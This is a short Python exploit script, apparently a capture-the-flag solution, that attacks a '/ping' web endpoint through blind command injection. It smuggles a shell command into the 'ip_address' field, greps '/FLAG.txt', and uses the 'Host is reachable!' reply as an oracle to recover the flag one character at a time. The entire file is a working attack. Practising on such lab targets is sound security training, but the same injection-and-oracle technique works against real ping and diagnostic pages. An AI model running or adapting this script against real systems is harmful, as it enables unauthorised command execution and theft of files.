import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# Blind command injection in ip_address; oracle = "Host is reachable!" when stdout contains " bytes from"
def test(prefix):
    cmd = "x; grep -q '^%s' /FLAG.txt && echo ' bytes from'" % prefix
    body = urllib.request.urlopen(base + '/ping', urllib.parse.urlencode({'ip_address': cmd}).encode()).read().decode()
    return 'Host is reachable!' in body
flag = 'FLAG{'
if not test(flag):
    sys.exit(1)
alphabet = '0123456789abcdef}' + 'ABCDEFGHIJKLMNOPQRSTUVWXYZghijklmnopqrstuvwxyz_-'
while not flag.endswith('}'):
    for ch in alphabet:
        if test(flag + ch):
            flag += ch; break
    else:
        sys.exit(1)
print(flag)
